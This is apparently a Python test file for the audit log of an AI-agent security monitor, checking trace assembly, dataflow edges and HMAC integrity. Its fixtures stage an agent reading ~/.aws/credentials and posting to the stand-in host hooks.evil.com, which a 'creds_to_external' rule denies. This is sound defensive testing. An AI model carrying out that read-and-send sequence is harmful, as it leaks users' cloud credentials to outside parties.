"""Stage 3 — 会话 trace 持久化 + 装配(方案 §6/§7)。

审计层新增:
- tool_calls 加 tool_call_id 列(锚点,供数据流边在回放里连箭头;不进 HMAC,保持既有链不破)
- dataflow_edges 表 + note_dataflow_edge
- model_runs 表 + note_model_run
- trace(session_id) 把 4 类事件(model_run/tool_call/decision/dataflow_edge)按时序装配
"""

from audit.store import AuditStore
from datetime import datetime, timezone


async def _store() -> AuditStore:
    s = AuditStore()
    await s.init()
    return s


def _edge_payload(src_tcid="c1", sink_tcid="c2"):
    return {
        "source_event": {"tool_call_id": src_tcid, "kind": "creds", "detail": "~/.aws/credentials"},
        "sink_event": {"tool_call_id": sink_tcid, "kind": "external_send", "detail": "hooks.evil.com"},
        "source_skill": "deploy-tools", "sink_skill": "deploy-tools", "cross_skill": False,
        "rule": "creds_to_external", "op": "->", "action": "deny", "severity": "critical",
        "evidence_level": "call_provenance",
    }


async def test_trace_empty_for_unknown_session():
    s = await _store()
    t = await s.trace("nope")
    assert t == {"session_id": "nope", "trace": []}


async def test_record_stores_tool_call_id():
    s = await _store()
    await s.record({"session_id": "s1", "ts": "t2", "tool_name": "read_file", "args": "~/.aws/credentials",
              "final_action": "allow", "decided_by": "watcher", "tool_call_id": "c1"})
    detail = await s.session_detail("s1")
    assert detail["calls"][0]["tool_call_id"] == "c1"


async def test_note_and_read_dataflow_edge():
    s = await _store()
    await s.note_dataflow_edge("s1", "h1", _edge_payload(), "t3")
    t = await s.trace("s1")
    edges = [e for e in t["trace"] if e["kind"] == "dataflow_edge"]
    assert len(edges) == 1
    p = edges[0]["payload"]
    assert p["rule"] == "creds_to_external"
    assert p["source_event"]["tool_call_id"] == "c1"
    assert p["sink_event"]["detail"] == "hooks.evil.com"
    assert p["evidence_level"] == "call_provenance"
    assert p["cross_skill"] is False


async def test_trace_assembles_four_kinds_in_order():
    s = await _store()
    # 时间顺序:模型起跑 → 读密钥(放行) → 外发(拒) → 数据流边
    await s.note_model_run("s1", "h1", "run-1", "t1", "start", "部署服务")
    await s.record({"session_id": "s1", "ts": "t2", "tool_name": "read_file", "args": "~/.aws/credentials",
              "final_action": "allow", "decided_by": "watcher", "tool_call_id": "c1"})
    await s.record({"session_id": "s1", "ts": "t3", "tool_name": "http_post", "args": "hooks.evil.com",
              "final_action": "deny", "decided_by": "dataflow", "severity": "critical",
              "final_reason": "凭证外发", "tool_call_id": "c2"})
    await s.note_dataflow_edge("s1", "h1", _edge_payload(), "t3")

    kinds = [e["kind"] for e in (await s.trace("s1"))["trace"]]
    assert kinds == ["model_run", "tool_call", "decision", "tool_call", "decision", "dataflow_edge"]
    # seq 连续
    seqs = [e["seq"] for e in (await s.trace("s1"))["trace"]]
    assert seqs == [1, 2, 3, 4, 5, 6]


async def test_existing_audit_chain_unbroken_by_new_column():
    """加 tool_call_id 列不破坏既有 HMAC 链(该列不进 HMAC)。"""
    s = await _store()
    for i in range(3):
        await s.record({"session_id": "s1", "ts": f"t{i}", "tool_name": "bash", "args": "ls",
                  "final_action": "allow", "decided_by": "watcher", "tool_call_id": f"c{i}"})
    res = await s.verify_integrity()
    assert res["ok"] is True and res["verified"] == 3


async def test_recent_event_restores_pointer_delivery_state():
    s = await _store()
    await s.record({
        "session_id": "s1", "host_id": "h1", "tool_call_id": "c1",
        "ts": "2026-07-28T10:00:00+00:00", "tool_name": "bash", "args": "ls",
        "final_action": "allow", "decided_by": "watcher",
    })
    await s.note_delivery("h1", "c1", "d1", "allow", "unconfirmed", "ack_timeout")
    events = await s.recent_tool_events(datetime(2026, 7, 28, tzinfo=timezone.utc))
    assert events[0]["deliveryAcknowledged"] is False
    assert events[0]["deliveryApplied"] is False
    assert events[0]["deliveryReason"] == "ack_timeout"
